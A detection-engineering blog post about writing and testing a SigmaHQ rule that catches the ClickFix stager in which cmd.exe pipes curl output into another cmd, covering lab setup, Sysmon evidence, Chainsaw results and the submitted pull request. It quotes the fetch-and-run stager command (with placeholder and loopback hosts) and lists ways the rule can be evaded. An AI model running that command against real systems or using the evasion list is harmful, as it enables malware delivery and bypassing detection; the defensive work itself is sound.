---
title: "My First SigmaHQ Rule: Detecting the ClickFix curl-Piped-to-cmd Stager"
date: 2026-12-08
draft: false
tags: ["sigma", "sigmahq", "detection-engineering", "clickfix", "sysmon", "chainsaw", "windows", "blue-team", "soc"]
summary: "I wrote a Sigma rule for the ClickFix stager that pipes curl straight into cmd, tested it in an isolated Windows 11 VM with Sysmon, checked it against SigmaHQ's own CI checks, and submitted it as a pull request. It is open and awaiting review."
---

*This rule grew out of [Tracing a Kongtuke ClickFix Infection from Kerberos Hostnames to C2 Beacons and a 4.4 MB Upload](/posts/pcap-clickfix-kongtuke/), where I analysed the network side of a ClickFix infection. This time I went after the endpoint side.*

## Goal

Write a detection rule for a ClickFix technique, prove it fires on a real Windows log and stays quiet on normal activity, and contribute it to [SigmaHQ](https://github.com/SigmaHQ/sigma), the main open-source library of detection rules.

## What ClickFix is

**In plain English:** a website shows a fake "Verify you are human" box or a fake error message. Instead of asking you to click pictures, it tells you to press a few keys and paste something. That something is a command the page has quietly copied to your clipboard. When you run it, you are the one who starts the malware, so no exploit or malicious attachment is needed.

**Technically:** the page's JavaScript writes the command to the clipboard, and the instructions walk the victim into running it, typically from the Windows Run box or a terminal window. One well-documented version is the Kongtuke stager:

```
cmd.exe /c start "" /min cmd /k "curl http://<ip>/a | cmd && exit"
```

It opens a minimized `cmd` window that runs `curl` against the attacker's server and **pipes the response straight into another `cmd`**. The downloaded batch commands run from memory and are never saved as a file, so there is no dropped file to scan. This command appears in [Malware-Traffic-Analysis's write-up of Kongtuke ClickFix activity](https://malware-traffic-analysis.net/2026/01/08/index.html) (2026-01-08).

## The gap

Before writing anything I checked whether SigmaHQ already had this, because a duplicate would waste a maintainer's time:

- I searched a fresh clone of the repository (master, 2026-12-08) for rules that match `curl` or `wget` output piped into `cmd`, and found none.
- The nearest existing rules don't overlap. For example, one needs `explorer.exe` as the parent plus lure keywords, one matches `curl` writing a file with `-o`, and one flags any use of `curl` at medium level, which is broad.
- I read the titles and descriptions of the roughly 400 (398) open pull requests through the GitHub API and searched them for ClickFix, `curl` and pipe-to-cmd. The ClickFix PRs I found were about other things, such as macOS, DNS staging and registry strings.

That search can miss a PR whose description doesn't use my keywords, so it is good but not perfect.

## The key insight: the pipe only exists in the parent

A tempting rule would look for `curl` and call that suspicious, but the process events show why that fails. The pipe character is part of the command line of the **`cmd.exe` that parses it**. The processes it starts see only their own half:

| Process | Its own CommandLine | Looks malicious? |
|---|---|---|
| Parent `cmd.exe` | `cmd /k "curl http://127.0.0.1/a \| cmd && exit"` | Yes: the pipe is here |
| Child `curl.exe` | `curl  http://127.0.0.1/a` | No |
| Child `cmd.exe` | `cmd` | No |

Here is the Sysmon event for `curl.exe`. Its own command line is just `curl http://127.0.0.1/a`, and the pipe only shows up in the **ParentCommandLine** field:

![Sysmon Process Create event for curl.exe with CommandLine curl http://127.0.0.1/a and ParentCommandLine cmd /k "curl http://127.0.0.1/a | cmd && exit"](/images/sigma/sigma-clickfix-pos-curl-parent-cmdline.png)

And the child `cmd.exe`, whose own command line is only `cmd`:

![Sysmon Process Create event for the child cmd.exe with CommandLine cmd and ParentCommandLine cmd /k "curl http://127.0.0.1/a | cmd && exit"](/images/sigma/sigma-clickfix-pos-child-cmd.png)

So the rule has to match **`cmd.exe` itself**, on the `CommandLine` field, and look for the whole pattern: a fetch tool, then a pipe, then `cmd`.

## The rule

```yaml
title: Potential ClickFix Payload Fetch Via Curl Piped To Cmd
id: 91b1faa4-0bde-4902-91ad-14dfa57b4d6b
status: experimental
description: |
    Detects a cmd.exe command line in which the output of curl or wget is piped straight into another cmd instance, so the downloaded batch commands run without ever being written to disk.
    This is the stager that ClickFix / fake CAPTCHA pages copy to the victim's clipboard, for example the KongTuke command 'cmd.exe /c start "" /min cmd /k "curl http://<ip>/a | cmd && exit"'.
references:
    - https://malware-traffic-analysis.net/2026/01/08/index.html
    - https://www.hendryadrian.com/kongtuke-clickfix-loader-campaign/
    - https://offensys.com/blog/detecting-clickfix-move-from-win-r-to-win-x
author: Anthony Hansen
date: 2026-12-08
tags:
    - attack.execution
    - attack.t1059.003
    - attack.t1204.004
    - attack.command-and-control
    - attack.t1105
logsource:
    category: process_creation
    product: windows
detection:
    selection_img:
        - Image|endswith: '\cmd.exe'
        - OriginalFileName: 'Cmd.Exe'
    selection_cli:
        # The pipe is part of the command line of the cmd.exe that runs it, e.g. cmd /k "curl http://1.2.3.4/a | cmd && exit"
        CommandLine|re: '(?i)\b(curl|wget)(\.exe)?\s[^|]{1,500}\|\s*"?(%comspec%|cmd)(\.exe)?\b'
    condition: all of selection_*
falsepositives:
    - Unlikely
level: high
regression_tests_path: regression_data/rules/windows/process_creation/proc_creation_win_cmd_clickfix_curl_piped_to_cmd/info.yml
```

How the pieces work:

| Part | What it does |
|---|---|
| `selection_img` | The process is `cmd.exe`, by path or by the original file name in its PE metadata, so a renamed copy still counts |
| `(?i)` | Case-insensitive match |
| `\b(curl\|wget)(\.exe)?\s` | `curl` or `wget`, with or without `.exe`, followed by whitespace |
| `[^\|]{1,500}` | The arguments (up to 500 characters) with **no pipe in between**, so the first pipe after the fetch tool is the one tested |
| `\\|\s*"?` | The pipe, optional spaces, and an optional opening quote |
| `(%comspec%\|cmd)(\.exe)?\b` | The pipe's destination is `cmd`, `cmd.exe` or `%comspec%` |

I used `level: high` because I can't think of a normal reason to pipe a download into `cmd` on a workstation, and `falsepositives: Unlikely` for the same reason. A reviewer may see it differently, which is one reason I'm waiting for their feedback.

## Validation before submitting

### Sigma's own checker

`sigma check` on the final file reports 0 errors, 0 condition errors and 0 issues:

![Terminal showing sigma check on the rule file finishing with Found 0 errors, 0 condition errors and 0 issues](/images/sigma/sigma-clickfix-sigma-check-clean.png)

### SigmaHQ's CI checks, run locally

SigmaHQ runs a set of automated checks on every pull request. Before submitting, the rule was run through those same checks against a clean copy of their repository with my two additions (the rule file and its test folder):

| Check | Result |
|---|---|
| `yamllint` (strict) | Passed |
| `sigma check` with SigmaHQ's own validation config | 0 issues |
| Duplicate rule `id` | No other rule uses mine |
| `tests/test_rules.py` | 11 tests passed |
| `tests/test_logsource.py` | 3 tests passed |

The strict `sigma check` was useful. On an earlier draft, it flagged an ATT&CK problem: I had tagged `attack.t1105` (Ingress Tool Transfer) without its tactic. SigmaHQ requires each technique tag to come with its tactic tag, so I added `attack.command-and-control`.

One check I couldn't run is their regression test against my sample file, which runs on GitHub when the PR is opened. Chainsaw (below) covers the same question.

### Checking for false positives

With the draft rule, I also ran the rule over public Windows event logs that don't contain ClickFix: the EVTX-ATTACK-SAMPLES and Hayabusa sample sets (about 83,000 events), plus Nextron's clean Windows 10 and Windows 11 baseline logs (707 EVTX files). There were **0 matches**. That shows it doesn't fire on those logs; it does not prove it never would in a real environment.

I also searched those public sets for a positive example (a pipe-to-cmd event) and found none. That is why I generated my own.

## The lab

Running a ClickFix-style command, even a harmless one, belongs in a throwaway machine:

- **Hypervisor:** KVM/libvirt on my Arch Linux laptop.
- **Guest:** Windows 11 (build 10.0.26100), unactivated, with a local account, and **no network adapter at all**, so it can't reach the internet or my network.
- **Logging:** Sysmon v15.22 with its default configuration. Sysmon Event ID 1 (Process Create) records the full command line and the parent's command line, which is what this rule needs.
- **Getting files in:** Sysmon went in on a small virtual CD, a read-only ISO built on the host.
- **Getting data out:** I shut the VM down and copied files out of its disk image from the host.

## Testing in the VM

I used the loopback address `127.0.0.1` for the URL, so nothing is fetched from anywhere real. The rule only reads the command line, so the payload doesn't matter.

**Positive test** (the Kongtuke command, with the server replaced by loopback):

```
cmd.exe /c start "" /min cmd /k "curl http://127.0.0.1/a | cmd && exit"
```

**Negative test** (same tool, same URL, no pipe, writing to a file in the user's Temp folder):

```
cmd.exe /c curl http://127.0.0.1/a -o ...\Temp\test.txt
```

I pulled the Process Create events back out of Sysmon with PowerShell:

```powershell
Get-WinEvent -LogName Microsoft-Windows-Sysmon/Operational -FilterXPath "*[System[EventID=1]]" |
  Where-Object { $_.Message -match 'curl' } | Select-Object -First 6 |
  Format-List TimeCreated, Message
```

The negative test's `cmd.exe` (PID 3980) has no pipe in its command line:

![Sysmon Process Create event for cmd.exe with CommandLine cmd.exe /c curl http://127.0.0.1/a -o to a test.txt file in the Temp folder, parent explorer.exe](/images/sigma/sigma-clickfix-neg-cmd-curl-to-file.png)

And its `curl.exe` child (PID 5316) is just a download to a file:

![Sysmon Process Create event for curl.exe with CommandLine curl http://127.0.0.1/a -o to a test.txt file in the Temp folder](/images/sigma/sigma-clickfix-neg-curl-to-file.png)

### Running the rule with Chainsaw

I exported the Sysmon log (1.1 MiB) and ran the rule against it with [Chainsaw](https://github.com/WithSecureOpenSource/chainsaw) v2.18.1:

```
chainsaw hunt -s proc_creation_win_cmd_clickfix_curl_piped_to_cmd.yml --mapping sigma-event-logs-all.yml sysmon-clickfix-test-v1.evtx
```

**Result: 2 detections on 2 documents**, both for the positive test:

| Time (UTC) | Record | PID | Parent | CommandLine |
|---|---|---|---|---|
| 22:49:25 | 38 | 4696 | explorer.exe | `"C:\WINDOWS\system32\cmd.exe" /c start "" /min cmd /k "curl http://127.0.0.1/a \| cmd && exit"` |
| 22:49:26 | 42 | 8148 | cmd.exe (4696) | `cmd /k "curl http://127.0.0.1/a \| cmd && exit"` |

The negative test (PID 3980) produced **no hit**. The `curl.exe` and child `cmd` processes aren't matched either, as the table above predicts.

One launch gives **two alerts**, because both the outer `cmd /c start` and the inner `cmd /k` carry the pipe in their command lines. That is expected for this command, and in a real SOC I'd group the two by their parent-child chain.

## Test data for SigmaHQ

SigmaHQ lets a contributor attach a small sample log that their automated test runs the rule against, and asks for a single event that should match. I used record 42, the inner `cmd /k`, and exported only that event on the VM with `wevtutil`, naming the file after the rule's id:

```powershell
wevtutil epl Microsoft-Windows-Sysmon/Operational "$env:USERPROFILE\Desktop\91b1faa4-0bde-4902-91ad-14dfa57b4d6b.evtx" "/q:*[System[(EventRecordID=42)]]"
```

Event Viewer, opened on the exported file, shows exactly one event, the Process Create at 22:49:26.243 UTC:

![PowerShell window showing the wevtutil export command, with Event Viewer open on the exported file listing a single Sysmon Event 1 at 22:49:26 UTC](/images/sigma/sigma-clickfix-wevtutil-single-event.png)

Then I shut the VM down, copied the file out of its disk image, and ran Chainsaw on just that file: **1 detection** on record 42.

I added a small `info.yml` that tells SigmaHQ's runner where the sample is and that exactly one match is expected (`match_count: 1`), and a `regression_tests_path` line at the end of the rule that points to it.

## Submitting the pull request

I forked SigmaHQ's repository, created a branch, and used `git status` to check that only the two new paths were untracked:

![Terminal showing git status on the branch rule-clickfix-curl-pipe-cmd listing two untracked paths: the regression_data folder for the rule and the rule file itself](/images/sigma/sigma-clickfix-git-status.png)

The commit message follows SigmaHQ's convention, `new: Potential ClickFix Payload Fetch Via Curl Piped To Cmd`, and I filled in their pull request template. The PR is **[SigmaHQ/sigma#6735](https://github.com/SigmaHQ/sigma/pull/6735)**. It adds three files: the rule, the sample `.evtx` and `info.yml`.

**Status as of 2026-12-08: open and awaiting review.** It has not been merged. When I last looked, GitHub showed the automated checks as "action required", which is normal for a first-time contributor until a maintainer approves them to run.

## MITRE ATT&CK mapping

| Technique | ID | Evidence |
|---|---|---|
| Command and Scripting Interpreter: Windows Command Shell | T1059.003 | The pipeline runs inside `cmd.exe` |
| User Execution: Malicious Copy and Paste | T1204.004 | The ClickFix pattern the command comes from. The lure page itself isn't part of my test, so the rule sees the pasted command's effect, not the lure. |
| Ingress Tool Transfer | T1105 | `curl` fetching the payload (tagged together with the command-and-control tactic) |

## Limits of the rule

These come from reading my own regex, not from testing every variant:

- **It only covers `cmd` as the destination.** A pipe into PowerShell (`| iex`), `sh` or `mshta` doesn't match. The PowerShell variants of ClickFix need their own rule, which I plan to write next.
- **It only looks for `curl` and `wget`.** Other fetchers (`certutil`, `bitsadmin`, PowerShell's `iwr`) are out of scope.
- **An extra pipe in the middle breaks the match.** `[^|]{1,500}` stops at the first pipe, so `curl <url> | more | cmd` would slip through. So would more than 500 characters between `curl` and the pipe.
- **A full path to the destination doesn't match.** `| C:\Windows\System32\cmd.exe` fails, because the regex expects `cmd` or `%comspec%` right after the pipe.
- **Command-line obfuscation could evade it.** Sysmon logs the command line as typed, so inserting carets (`cu^rl`, `c^md`) or quotes, or building the name with environment-variable substrings, would change the text the regex sees.
- **The pipe has to be on a `cmd.exe` command line.** If the same pipeline sits inside a batch file, the `cmd.exe` command line only shows the file name.
- **I tested one launch form on one Windows build.** I tested the Kongtuke command on Windows 11, with `curl` only. I didn't test `wget` or other ways of starting it.

## Detection engineering lessons

- **Find which process holds the evidence.** `curl.exe` and the child `cmd` look harmless. Reading the Sysmon fields side by side showed that only the parent `cmd.exe` shows the whole pipeline.
- **Always run a negative control.** `curl -o` with the same URL is the closest ordinary-looking command, so it is the test most likely to expose a false positive.
- **Expect more than one alert per attack.** Two `cmd.exe` processes carry the pipe, so one launch is two hits.
- **Let the validator argue with you.** SigmaHQ's strict `sigma check` found a tagging error that the ordinary check wouldn't have.
- **No public sample means you make one.** Searching public EVTX collections found no matching event, so I generated my own in an isolated VM and trimmed it to one event.
- **A passing test isn't proof of coverage.** The rule passed everything I could run, but the limits above are still there, and a maintainer will probably know of cases I haven't.

## What's next

- Respond to review comments on [PR #6735](https://github.com/SigmaHQ/sigma/pull/6735) and update this post when it is merged, changed or closed.
- Write the PowerShell variant as a separate rule.

## Ethics

Everything ran in an isolated VM with no network adapter, using a loopback address, so no real payload was fetched or run. The rule and test data are shared so defenders can use them. The only identifiers in the sample file are the lab VM's computer name (`DESKTOP-8B16EEB`) and its local user (`wraith`).
